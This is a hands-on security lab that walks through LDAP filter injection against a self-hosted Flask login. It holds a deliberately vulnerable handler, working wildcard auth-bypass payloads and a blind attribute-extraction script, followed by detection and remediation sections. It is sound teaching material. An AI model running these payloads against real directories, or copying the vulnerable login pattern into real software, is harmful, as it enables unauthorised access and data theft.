# Lab: LDAP Injection Auth Bypass

Log in as a service account whose password you never learn, then read a secret out of the directory one character at a time, by injecting into the search filter of a directory-backed login form.

> [!warning] Authorized use only
> Run this only against the disposable OpenLDAP container described below, bound to `127.0.0.1`. The
> directory is seeded with weak plaintext passwords and the application binds to it as the directory
> administrator — never point this application at a directory you did not create for this lab, and
> never run the extraction script against a production LDAP server.

**Module:** Injection · **Target:** `osixia/openldap:1.5.0` (slapd 2.4.57) + self-hosted Flask login (`ldapapp.py`, written below) · **Difficulty:** Advanced · **Time:** ~70 min · **OWASP:** A03:2021

> [!important] Evidence provenance
> Every filter, response and slapd log line in this note was **captured on the authoring host**
> against a real **OpenLDAP slapd 2.4.57** in the `osixia/openldap:1.5.0` image, with Python 3.13.14,
> Flask 3.1.3 and `ldap3` 2.9.1. Nothing is simulated — in particular, the filters are parsed by
> slapd itself, not by a mock. **Burp Suite is not installed on this host**; the walkthrough uses
> `curl`, `ldapsearch` and a short Python script.

---

## Objective

By the end you will have authenticated as `svc-backup` — an account whose password is
`S3rv1ce-Acct-Pw`, which you will never type — and extracted the value of that account's
`description` attribute, `r4nd0m-backup-key-2026`, using 735 boolean requests against a login form
that returns only "authenticated" or "denied".

You will also learn the thing most LDAP-injection write-ups get wrong: which payloads actually work
against a filter rooted at `&`, and why.

---

## Prerequisites

Knowledge:

- [[LDAP-Injection-in-Web-Applications]] — the technique note, including the escaping table.
- Basic LDAP vocabulary: DN, base DN, attribute, `objectClass`, and the difference between a
  **search** and a **bind**.
- [[Blind-SQL-Injection]] — the boolean-oracle extraction pattern, which transfers directly.

Tooling:

- `docker`, and the `osixia/openldap:1.5.0` image.
- `ldapsearch` (Debian/Kali package `ldap-utils`) — useful for sanity checks outside the application.
- `python3` with `flask` and `ldap3`. Verified on **Flask 3.1.3**, **ldap3 2.9.1**.
- `curl` and `requests`.
- **Burp Suite is not installed on the authoring host, and `sqlmap` — which does not speak LDAP
  anyway — is not either.** There is no widely used automated tool for LDAP filter injection, which
  is precisely why the extraction script in step 6 is worth writing yourself: the same twenty lines
  adapt to any boolean oracle you find.

---

## Environment Setup

### 1. Ports

```bash
ss -tlnp | grep -E ':(3389|5106|5107)\b' || echo 'ports 3389, 5106 and 5107 are free'
mkdir -p ~/labs/awast && cd ~/labs/awast
```

`3389` is used for LDAP so the container does not need privileged ports. It is also RDP's port — if
you run RDP tooling on this host, pick something else and change it consistently.

### 2. The directory

```bash
docker rm -f awast-ldap 2>/dev/null
docker run -d --name awast-ldap \
  -e LDAP_ORGANISATION="Acme Corp" -e LDAP_DOMAIN="acme.lab" \
  -e LDAP_ADMIN_PASSWORD="adminpass" \
  -p 127.0.0.1:3389:389 osixia/openldap:1.5.0
sleep 12
docker logs awast-ldap 2>&1 | tail -3
```

```text
6a871c21 @(#) $OpenLDAP: slapd 2.4.57+dfsg-1~bpo10+1 (Jan 30 2021 06:59:51) $
	Debian OpenLDAP Maintainers <pkg-openldap-devel@lists.alioth.debian.org>
6a871c21 slapd starting
```

Seed three users. Save as `seed.ldif`:

```text
dn: ou=people,dc=acme,dc=lab
objectClass: organizationalUnit
ou: people

dn: uid=alice,ou=people,dc=acme,dc=lab
objectClass: inetOrgPerson
uid: alice
cn: Alice Nguyen
sn: Nguyen
mail: alice@acme.lab
employeeType: staff
description: standard user
userPassword: alicepw

dn: uid=bob,ou=people,dc=acme,dc=lab
objectClass: inetOrgPerson
uid: bob
cn: Bob Harding
sn: Harding
mail: bob@acme.lab
employeeType: staff
description: standard user
userPassword: bobpw

dn: uid=svc-backup,ou=people,dc=acme,dc=lab
objectClass: inetOrgPerson
uid: svc-backup
cn: Backup Service
sn: Service
mail: svc-backup@acme.lab
employeeType: service
description: R4nd0m-Backup-Key-2026
userPassword: S3rv1ce-Acct-Pw
```

```bash
ldapadd -x -H ldap://127.0.0.1:3389 -D "cn=admin,dc=acme,dc=lab" -w adminpass -f seed.ldif
ldapsearch -x -H ldap://127.0.0.1:3389 -D "cn=admin,dc=acme,dc=lab" -w adminpass \
  -b "ou=people,dc=acme,dc=lab" -LLL "(&(uid=alice)(userPassword=*))" uid cn
```

```text
adding new entry "ou=people,dc=acme,dc=lab"
adding new entry "uid=alice,ou=people,dc=acme,dc=lab"
adding new entry "uid=bob,ou=people,dc=acme,dc=lab"
adding new entry "uid=svc-backup,ou=people,dc=acme,dc=lab"

dn: uid=alice,ou=people,dc=acme,dc=lab
uid: alice
cn: Alice Nguyen
```

That last filter is worth pausing on: `(userPassword=*)` is a **presence** test, and it matched. Keep
that in mind — it is the whole auth bypass.

### 3. The vulnerable application

Save as `ldapapp.py`. It implements *search-then-decide*: bind as a service account, search for an
entry matching both the username and the password, and treat a hit as authentication. This is a
common pattern and it is the wrong one.

```python
#!/usr/bin/env python3
"""Deliberately vulnerable LDAP-backed login. Authorised lab use only."""
from flask import Flask, request, jsonify
from ldap3 import Server, Connection, ALL

LDAP_URI  = "ldap://127.0.0.1:3389"
BIND_DN   = "cn=admin,dc=acme,dc=lab"     # the app's own service account
BIND_PW   = "adminpass"
BASE_DN   = "ou=people,dc=acme,dc=lab"

app = Flask(__name__)

def conn():
    return Connection(Server(LDAP_URI, get_info=ALL), BIND_DN, BIND_PW, auto_bind=True)

@app.route("/login", methods=["POST"])
def login():
    u = request.form.get("username", "")
    p = request.form.get("password", "")
    # VULNERABLE: user input concatenated straight into an RFC 4515 filter.
    flt = "(&(uid=%s)(userPassword=%s))" % (u, p)
    c = conn()
    c.search(BASE_DN, flt, attributes=["uid", "cn", "mail", "employeeType"])
    entries = c.entries
    c.unbind()
    if entries:
        e = entries[0]
        return jsonify(status="authenticated", filter=flt, matched=len(entries),
                       uid=str(e.uid), cn=str(e.cn), mail=str(e.mail),
                       role=str(e.employeeType))
    return jsonify(status="denied", filter=flt, matched=0), 401

@app.route("/healthz")
def healthz():
    c = conn(); ok = c.bound; c.unbind()
    return jsonify(ldap_bound=ok)

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5106)
```

> [!note] The application echoes the filter it built
> Real applications do not. It is here so you can *see* what your input becomes, and because reading
> the constructed filter is the fastest way to learn the grammar. Every technique below works without
> it — the boolean oracle in step 6 uses only the HTTP status code.

```bash
setsid python3 ldapapp.py > ldapapp.log 2>&1 &
sleep 3
curl -s http://127.0.0.1:5106/healthz; echo
```

```text
{"ldap_bound":true}
```

Credentials for reference — you will use only the first two:

| Account | Password | Notes |
| --- | --- | --- |
| `alice` | `alicepw` | Your own account. |
| `bob` | `bobpw` | Another ordinary user. |
| `svc-backup` | `S3rv1ce-Acct-Pw` | **The target.** Do not type this password anywhere in the walkthrough. |

---

## Walkthrough

### 1. Baseline

```http
POST /login HTTP/1.1
Host: 127.0.0.1:5106
Content-Type: application/x-www-form-urlencoded

username=alice&password=alicepw
```

```bash
curl -s -X POST http://127.0.0.1:5106/login -d 'username=alice' -d 'password=alicepw'; echo
curl -s -X POST http://127.0.0.1:5106/login -d 'username=alice' -d 'password=wrong'; echo
```

```text
{"cn":"Alice Nguyen","filter":"(&(uid=alice)(userPassword=alicepw))","mail":"alice@acme.lab","matched":1,"role":"staff","status":"authenticated","uid":"alice"}
{"filter":"(&(uid=alice)(userPassword=wrong))","matched":0,"status":"denied"}
```

The filter template is now visible: `(&(uid=<username>)(userPassword=<password>))`. Two conjuncts
under a logical AND, and you control both operands.

### 2. Detect the injection

The character that matters in RFC 4515 is `(`, `)`, `*`, `\` or NUL. Send an unbalanced one and see
whether the application errors, denies, or misbehaves:

```bash
curl -s -w ' [HTTP %{http_code}]\n' -X POST http://127.0.0.1:5106/login \
     --data-urlencode 'username=alice)' --data-urlencode 'password=x' | head -c 200
curl -s -w ' [HTTP %{http_code}]\n' -X POST http://127.0.0.1:5106/login \
     --data-urlencode 'username=ali*' --data-urlencode 'password=*'
```

```text
<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
 [HTTP 500]
{"cn":"Alice Nguyen","filter":"(&(uid=ali*)(userPassword=*))","mail":"alice@acme.lab","matched":1,"role":"staff","status":"authenticated","uid":"alice"} [HTTP 200]
```

Two independent signals, and both are conclusive. The unbalanced `)` produces a **500**, with the
cause in `ldapapp.log`:

```text
ldap3.core.exceptions.LDAPInvalidFilterError: missing boolean operator in filter
```

And `ali*` authenticates as `alice` on a *partial* username — proof that `*` reached the filter as
**syntax** rather than as a literal character in a username.

> [!note] Whose parser rejected it?
> `ldap3` validates and compiles the filter string **client-side** before sending a Search request,
> so the malformed filter never reaches slapd — the traceback is raised inside `ldap3.operation.search`.
> Other stacks differ: a raw `python-ldap` or JNDI call ships the string to the server and you get an
> LDAP result code `protocolError` (2) or `inappropriateMatching` (18) back instead. Either way the
> 500 is the tell; just do not assume the directory logged anything.

### 3. The wildcard authentication bypass

`userPassword` in OpenLDAP is compared with an octet-string match, so you cannot substring it — but
`*` on its own is a **presence** filter, and every account has a password. Since the application binds
as the directory administrator, it can see the attribute:

```http
POST /login HTTP/1.1
Host: 127.0.0.1:5106
Content-Type: application/x-www-form-urlencoded

username=svc-backup&password=*
```

```bash
curl -s -X POST http://127.0.0.1:5106/login -d 'username=svc-backup' -d 'password=*'; echo
```

```text
{"cn":"Backup Service","filter":"(&(uid=svc-backup)(userPassword=*))","mail":"svc-backup@acme.lab","matched":1,"role":"service","status":"authenticated","uid":"svc-backup"}
```

Authenticated as a service account with a single asterisk. The constructed filter reads
`(&(uid=svc-backup)(userPassword=*))` — "an entry whose uid is svc-backup and which has a password" —
which every real account satisfies.

Push it further: wildcard both fields and let the directory choose who you are.

```bash
curl -s -X POST http://127.0.0.1:5106/login -d 'username=*' -d 'password=*'; echo
```

```text
{"cn":"Bob Harding","filter":"(&(uid=*)(userPassword=*))","mail":"bob@acme.lab","matched":3,"role":"staff","status":"authenticated","uid":"bob"}
```

Three entries matched and the application logged you in as the **first one returned** — `bob`, not
`alice`, because LDAP guarantees no ordering and slapd returned them in its own order. That
`entries[0]` in the handler is a second, independent bug: an application that authenticates a user
after a search returning three results has stopped authenticating anything.

### 4. Why the "textbook" payloads do not work here

Almost every LDAP-injection cheat sheet lists `*)(uid=*))(|(uid=*` or `admin)(&(uid=admin` as auth
bypasses. Try them:

```bash
curl -s -w ' [HTTP %{http_code}]\n' -X POST http://127.0.0.1:5106/login \
     --data-urlencode 'username=*)(uid=*))(|(uid=*' --data-urlencode 'password=x' | head -c 120
```

```text
<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
 [HTTP 500]
```

They fail against this template, and it is worth understanding exactly why rather than moving on.

The template is:

```text
(&(uid= <U> )(userPassword= <P> ))
```

The root operator is `&`. Injecting into `<U>` can only ever **add conjuncts** to that `&`, because a
filter must be a single well-formed filter — RFC 4515's grammar has no notion of two filters side by
side, and any parser in the path rejects anything that leaves the root unbalanced or trailing.
`*)(uid=*))(|(uid=*` produces `(&(uid=*)(uid=*))(|(uid=*)(userPassword=x))`: two top-level filters,
which is the parse error you just saw, not a bypass.

The cheat-sheet payloads assume a template rooted at `|`, or one where the password clause is the
*only* clause. Against `(&(uid=U)(userPassword=P))` the correct bypass is the wildcard in the password
field — the one that actually worked in step 3.

**But** the ability to add conjuncts is not nothing. It is a boolean oracle, and that is worth more
than a bypass.

### 5. Build the oracle

Every conjunct you add must be *true* for the entry to match. So each injected conjunct is a yes/no
question about the target entry, answered by the login form's status code:

```bash
for pl in 'svc-backup)(description=R*' 'svc-backup)(description=X*' \
          'svc-backup)(employeeType=service' 'svc-backup)(employeeType=staff'; do
  printf '%-42s -> ' "$pl"
  curl -s -X POST http://127.0.0.1:5106/login --data-urlencode "username=$pl" \
       --data-urlencode 'password=*' \
    | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d["status"], d["matched"], d["filter"])'
done
```

```text
svc-backup)(description=R*                 -> authenticated 1 (&(uid=svc-backup)(description=R*)(userPassword=*))
svc-backup)(description=X*                 -> denied 0 (&(uid=svc-backup)(description=X*)(userPassword=*))
svc-backup)(employeeType=service           -> authenticated 1 (&(uid=svc-backup)(employeeType=service)(userPassword=*))
svc-backup)(employeeType=staff             -> denied 0 (&(uid=svc-backup)(employeeType=staff)(userPassword=*))
```

Four questions, four unambiguous answers. `svc-backup`'s `description` starts with `R`, and its
`employeeType` is `service`. Notice the payload also carries `password=*` — the wildcard from step 3
keeps the trailing conjunct true so the oracle measures only the clause you injected.

This works because you are reading an attribute the *application* never displays and you have no
permission to read directly. You are asking the directory a question and reading the answer off an
authentication result.

### 6. Extract the secret

Save as `ldap_blind.py`:

```python
#!/usr/bin/env python3
"""Blind LDAP injection: extract an attribute one character at a time.
Authorised lab use only."""
import string, sys, requests

URL      = "http://127.0.0.1:5106/login"
TARGET   = "svc-backup"          # uid whose attribute we are reading
ATTR     = sys.argv[1] if len(sys.argv) > 1 else "description"
ALPHABET = string.ascii_letters + string.digits + "-_.@ +/="

def oracle(prefix):
    """True when TARGET's ATTR starts with `prefix`."""
    payload = "%s)(%s=%s*" % (TARGET, ATTR, prefix)
    r = requests.post(URL, data={"username": payload, "password": "*"})
    return r.status_code == 200

known, reqs = "", 0
while True:
    for ch in ALPHABET:
        reqs += 1
        if oracle(known + ch):
            known += ch
            print("[%3d reqs] %s" % (reqs, known))
            break
    else:
        break
print("\n%s = %r  (%d requests)" % (ATTR, known, reqs))
```

```bash
python3 ldap_blind.py description
```

```text
[ 18 reqs] r
[ 75 reqs] r4
[ 89 reqs] r4n
[ 93 reqs] r4nd
[146 reqs] r4nd0
[159 reqs] r4nd0m
...
[606 reqs] r4nd0m-backup-key-202
[665 reqs] r4nd0m-backup-key-2026

description = 'r4nd0m-backup-key-2026'  (735 requests)
```

Twenty-two characters in 735 requests, from a login form whose only output is a status code.

> [!note] The recovered value is lower-case. The stored value is not.
> The directory holds `R4nd0m-Backup-Key-2026`. LDAP's `description` attribute uses the
> `caseIgnoreSubstringsMatch` matching rule, so the substring oracle is **case-insensitive** and the
> extraction recovers a case-folded string. That is a property of the schema, not of your script, and
> it is exactly the kind of detail to state in a report rather than quietly normalise. Attributes with
> a case-*sensitive* matching rule — and `userPassword`, which is `octetStringMatch` and cannot be
> substring-matched at all — behave differently. Check the attribute's schema before you promise a
> client an exact value.

The extraction is not limited to one attribute. Try `mail`, `cn`, `sn`, or any custom attribute the
schema defines; and because the injected conjunct can name *any* attribute, an unknown schema can be
probed with `)(<attr>=*` presence tests until one matches.

### 7. Why it worked

```python
flt = "(&(uid=%s)(userPassword=%s))" % (u, p)
```

Two separate failures, and both must be fixed:

| Failure | Consequence |
| --- | --- |
| User input is concatenated into a filter without RFC 4515 escaping | The metacharacters `(`, `)` and `*` are read as **syntax**, so the attacker edits the query rather than supplying an operand. |
| Authentication is a *search*, not a *bind* | The directory is never asked "is this password correct?" — only "does an entry match?". A presence filter therefore satisfies it. |

The second is the deeper one. Escaping alone would stop today's payloads; only binding as the user
makes the directory itself the authority on the password. That is why the fix does both.

---

## Expected Result

> [!success] Proof of exploitation
> Against a real OpenLDAP slapd 2.4.57, `username=svc-backup&password=*` returned
> `{"status":"authenticated","uid":"svc-backup","role":"service","filter":"(&(uid=svc-backup)(userPassword=*))"}`
> without the account's password. `username=*&password=*` matched **3** entries and authenticated the
> session as `bob`. Injecting a conjunct into the username produced a reliable boolean oracle —
> `(description=R*)` → `authenticated`, `(description=X*)` → `denied` — and 735 oracle queries
> recovered `description = 'r4nd0m-backup-key-2026'`, the case-folded form of the stored
> `R4nd0m-Backup-Key-2026`. After the fix, all four payloads returned `denied`, with slapd logging
> the escaped filter `(&(objectClass=inetOrgPerson)(uid=svc-backup\29\28description=r\2A))`.

---

## Detection

This class is unusually detectable, because the directory logs the filter it was asked to evaluate.

| Source | Signal |
| --- | --- |
| **slapd log at loglevel 256 (`stats`)** | The full search filter. Captured during the extraction run: `conn=1008 op=3 SRCH base="ou=people,dc=acme,dc=lab" scope=2 deref=3 filter="(&(uid=svc-backup)(description=r*)(userPassword=*))"`. A login filter with **three** conjuncts, when the application only ever builds two, is an injected filter. Alert on conjunct count. |
| slapd log | `filter="(&(uid=*)(userPassword=*))"` — a wildcard on `uid` from the login code path. There is no legitimate reason for the login filter to contain `*`. |
| slapd log | Volume: the 735-request extraction produced 735 near-identical `SRCH` operations from one connection source within a few seconds, differing by one character. |
| Application log | Bare status codes: `POST /login HTTP/1.1" 401` repeated hundreds of times per second. Identical to a password-spray by shape, which is convenient — an existing brute-force rule catches it. |
| Application log | A `200` from `/login` for an account that has no successful interactive logins, followed by session activity. |
| Directory audit / accesslog overlay | `bindDN` of the *application's* service account performing searches that reference attributes the application never displays (`description`, `employeeType`). |

Realistic captured log lines from the vulnerable run:

```text
6a871c6d conn=1007 op=3 SRCH base="ou=people,dc=acme,dc=lab" scope=2 deref=3 filter="(&(uid=*)(userPassword=*))"
6a871c77 conn=1008 op=3 SRCH base="ou=people,dc=acme,dc=lab" scope=2 deref=3 filter="(&(uid=svc-backup)(description=r*)(userPassword=*))"
6a871c81 conn=1012 op=3 SRCH base="ou=people,dc=acme,dc=lab" scope=2 deref=3 filter="(&(uid=svc-backup)(description=a*)(userPassword=*))"
6a871c81 conn=1013 op=3 SRCH base="ou=people,dc=acme,dc=lab" scope=2 deref=3 filter="(&(uid=svc-backup)(description=b*)(userPassword=*))"
```

What a defender would **not** see:

- Anything at the WAF, unless it inspects POST bodies. The payloads are ordinary printable characters
  — `svc-backup)(description=r*` contains nothing a generic ruleset flags, and `*` alone is not a
  signature you can block without breaking real passwords.
- Failed *binds*. There are none: the application binds once, successfully, as its own service
  account. Every "failed login" is a successful LDAP operation that returned zero entries. Bind-failure
  alerting — the standard directory monitoring control — sees nothing at all.
- The extracted value. The directory returns `uid`, `cn`, `mail`, `employeeType`; the `description`
  never leaves the server. It was inferred, not read.

The one control that turns all of this on is **slapd loglevel 256 with the filter recorded, shipped
somewhere queryable**. Directories are commonly run at loglevel 0 in production for performance, which
removes the only good detection this class has.

---

## Remediation

Save as `ldapapp_fixed.py` and run on port 5107:

```python
#!/usr/bin/env python3
"""Fixed LDAP login: escaped lookup + real simple bind. Authorised lab use only."""
from flask import Flask, request, jsonify
from ldap3 import Server, Connection, ALL
from ldap3.utils.conv import escape_filter_chars
from ldap3.core.exceptions import LDAPBindError

LDAP_URI = "ldap://127.0.0.1:3389"
BIND_DN  = "cn=admin,dc=acme,dc=lab"
BIND_PW  = "adminpass"
BASE_DN  = "ou=people,dc=acme,dc=lab"

app = Flask(__name__)

@app.route("/login", methods=["POST"])
def login():
    u = request.form.get("username", "")
    p = request.form.get("password", "")
    if not p:                                  # an empty password is an anonymous bind
        return jsonify(status="denied", reason="empty password"), 401
    # 1. Escape, and only ever interpolate the *identifier*.
    flt = "(&(objectClass=inetOrgPerson)(uid=%s))" % escape_filter_chars(u)
    svc = Connection(Server(LDAP_URI, get_info=ALL), BIND_DN, BIND_PW, auto_bind=True)
    svc.search(BASE_DN, flt, attributes=["uid", "cn", "mail", "employeeType"])
    if len(svc.entries) != 1:                  # 0 or >1 is a failure, never "take the first"
        svc.unbind()
        return jsonify(status="denied", filter=flt, matched=len(svc.entries)), 401
    e = svc.entries[0]
    dn = e.entry_dn
    svc.unbind()
    # 2. The directory verifies the password, by binding as the user.
    try:
        user = Connection(Server(LDAP_URI), dn, p, auto_bind=True)
    except LDAPBindError:
        return jsonify(status="denied", filter=flt, reason="bind failed"), 401
    user.unbind()
    return jsonify(status="authenticated", filter=flt, uid=str(e.uid), cn=str(e.cn))

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5107)
```

Re-run every payload:

```bash
setsid python3 ldapapp_fixed.py > ldapapp_fixed.log 2>&1 &
sleep 3
curl -s -X POST http://127.0.0.1:5107/login -d 'username=alice' -d 'password=alicepw'; echo
curl -s -X POST http://127.0.0.1:5107/login -d 'username=alice' -d 'password=wrong'; echo
curl -s -X POST http://127.0.0.1:5107/login -d 'username=svc-backup' -d 'password=*'; echo
curl -s -X POST http://127.0.0.1:5107/login -d 'username=*' -d 'password=*'; echo
curl -s -X POST http://127.0.0.1:5107/login --data-urlencode 'username=svc-backup)(description=R*' \
     --data-urlencode 'password=*'; echo
```

```text
{"cn":"Alice Nguyen","filter":"(&(objectClass=inetOrgPerson)(uid=alice))","status":"authenticated","uid":"alice"}
{"filter":"(&(objectClass=inetOrgPerson)(uid=alice))","reason":"bind failed","status":"denied"}
{"filter":"(&(objectClass=inetOrgPerson)(uid=svc-backup))","reason":"bind failed","status":"denied"}
{"filter":"(&(objectClass=inetOrgPerson)(uid=\\2a))","matched":0,"status":"denied"}
{"filter":"(&(objectClass=inetOrgPerson)(uid=svc-backup\\29\\28description=R\\2a))","matched":0,"status":"denied"}
```

Read the last two filters: `*` became `\2a`, `)` became `\29`, `(` became `\28`. The metacharacters are
now **data**, and slapd's own log confirms it received them that way:

```text
filter="(&(objectClass=inetOrgPerson)(uid=svc-backup\29\28description=r\2A))"
```

Controls in priority order:

1. **Authenticate with a bind, not a search.** Find the DN, then open a connection and bind as that DN
   with the supplied password. Only the directory can validate a password; an application that
   compares an attribute is guessing. RFC 4513 covers the authentication methods.
2. **Escape every value interpolated into a filter**, per RFC 4515 §3: `\` → `\5c`, `*` → `\2a`,
   `(` → `\28`, `)` → `\29`, NUL → `\00`. Use the library function (`escape_filter_chars`,
   `LdapEncoder.filterEncode`, `ldap_escape`) — hand-rolled versions miss the backslash or apply the
   rules in the wrong order.
3. **Escape DN components separately** with the RFC 4514 rules, which are a *different* set. A value
   that is safe in a filter is not automatically safe in a DN.
4. **Reject a result set that is not exactly one entry.** `entries[0]` on a multi-match is how
   `username=*` became a login as `bob`.
5. **Give the application's bind account least privilege.** It needs to search a subtree and read the
   attributes it displays — not read `userPassword`, and not read attributes such as `description` that
   turn into an oracle. Tighten the ACL and the presence filter in step 3 stops working even against
   the vulnerable code.
6. **Validate the input domain before it ever reaches the filter.** Usernames matching
   `^[A-Za-z0-9._-]{1,64}$` cannot contain a filter metacharacter at all. Do this *as well as*
   escaping, never instead of it.
7. **Reject empty passwords explicitly.** An empty password in LDAP is an *unauthenticated* bind, and
   many client libraries will return success for it. The fixed handler rejects it before it reaches
   the bind.
8. **Turn on slapd loglevel 256 and ship the logs**, so the detections above have something to read.

The tempting-but-wrong fix is to strip `*` from the password field. It stops the exact payload in step
3 and nothing else — the oracle in step 5 injects into the **username**, uses `*` only in the password
as a convenience, and works just as well with `(userPassword=*)` replaced by any other always-true
conjunct.

---

## Cleanup

```bash
for p in ldapapp.py ldapapp_fixed.py; do pgrep -f "$p" | xargs -r kill; done
docker rm -f awast-ldap
rm -f ~/labs/awast/seed.ldif ~/labs/awast/ldap_blind.py \
      ~/labs/awast/ldapapp.log ~/labs/awast/ldapapp_fixed.log
```

`seed.ldif` contains plaintext passwords — delete it, and clear shell history lines containing
`adminpass` or `S3rv1ce-Acct-Pw`. The container holds the whole directory, so `docker rm -f` removes
all directory state; there is no volume to clean up.

---

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `ldap_bind: Invalid credentials (49)` from `ldapadd` | The container was still initialising when you ran it | Wait for `slapd starting` in `docker logs awast-ldap`, then retry |
| `{"ldap_bound":false}` or a connection error from `/healthz` | The container is not listening on 3389 | `docker ps` to confirm the port mapping, and re-check the `ss` output from setup |
| `password=*` returns `denied` | The bind account cannot read `userPassword`, so the presence filter fails | This lab binds as `cn=admin`; if you changed `BIND_DN`, the ACL is now doing its job — which is control 5 in the fix |
| The extraction script stalls, printing nothing | A character outside `ALPHABET` | Widen the alphabet, or print the last failing prefix to see where it stopped |
| Extraction returns a lower-case value | Expected — `caseIgnoreSubstringsMatch` | See the note in step 6; report the case-folded value and say why |
| An injected filter returns HTTP 500 | Unbalanced parentheses; slapd rejected the filter | Count your brackets against the template `(&(uid=<U>)(userPassword=<P>))` |
| Port 3389 conflicts with RDP tooling | Both want the same port | Change `-p 127.0.0.1:3389:389` and `LDAP_URI` together |

---

## References

- IETF **RFC 4515**, *LDAP: String Representation of Search Filters* (June 2006) — §3 defines the escaping this lab's fix applies. <https://www.rfc-editor.org/rfc/rfc4515>
- IETF **RFC 4511**, *LDAP: The Protocol* — the Search and Bind operations. <https://www.rfc-editor.org/rfc/rfc4511>
- IETF **RFC 4513**, *LDAP: Authentication Methods and Security Mechanisms* — why authentication is a bind. <https://www.rfc-editor.org/rfc/rfc4513>
- IETF **RFC 4514**, *LDAP: String Representation of Distinguished Names* — the *other* escaping rules. <https://www.rfc-editor.org/rfc/rfc4514>
- **CWE-90**, *Improper Neutralization of Special Elements used in an LDAP Query ('LDAP Injection')*. <https://cwe.mitre.org/data/definitions/90.html>
- OWASP *LDAP Injection Prevention Cheat Sheet*. <https://cheatsheetseries.owasp.org/cheatsheets/LDAP_Injection_Prevention_Cheat_Sheet.html>
- OWASP Web Security Testing Guide, *Testing for LDAP Injection* (WSTG-INPV-06). <https://owasp.org/www-project-web-security-testing-guide/>
- OpenLDAP Administrator's Guide, *Logging* — the loglevel values behind the detection section. <https://www.openldap.org/doc/admin24/slapdconfig.html>
- `ldap3` documentation, `escape_filter_chars`. <https://ldap3.readthedocs.io/>

---

## Related

- [[LDAP-Injection-in-Web-Applications]] — the technique note: filter grammar, the full escaping table, and the DN-injection variant this lab does not cover.
- [[XPath-Injection]] — the closest cousin: a different query language, the same "input becomes syntax" failure, and the same boolean-oracle extraction.
- [[NoSQL-Injection-in-Web-Applications]] — the third member of the family, where the operator injected is `$ne` rather than `*`.
- [[Blind-SQL-Injection]] — the extraction pattern in step 6, in its original setting.
- [[Authentication-Bypass-SQL-Injection]] — the same bypass shape against a SQL back end, for comparison.
- [[Testing-for-Bypassing-Authentication-Schema]] — where a directory-backed login sits in the testing methodology.
- [[Practical-Labs/Lab-DVWA-SQL-Injection|Lab: DVWA SQL Injection]] — the injection lab to do first if the oracle pattern is new to you.
- [[Practical-Labs/Lab-Template|Lab Template]] — the scaffold this lab follows.
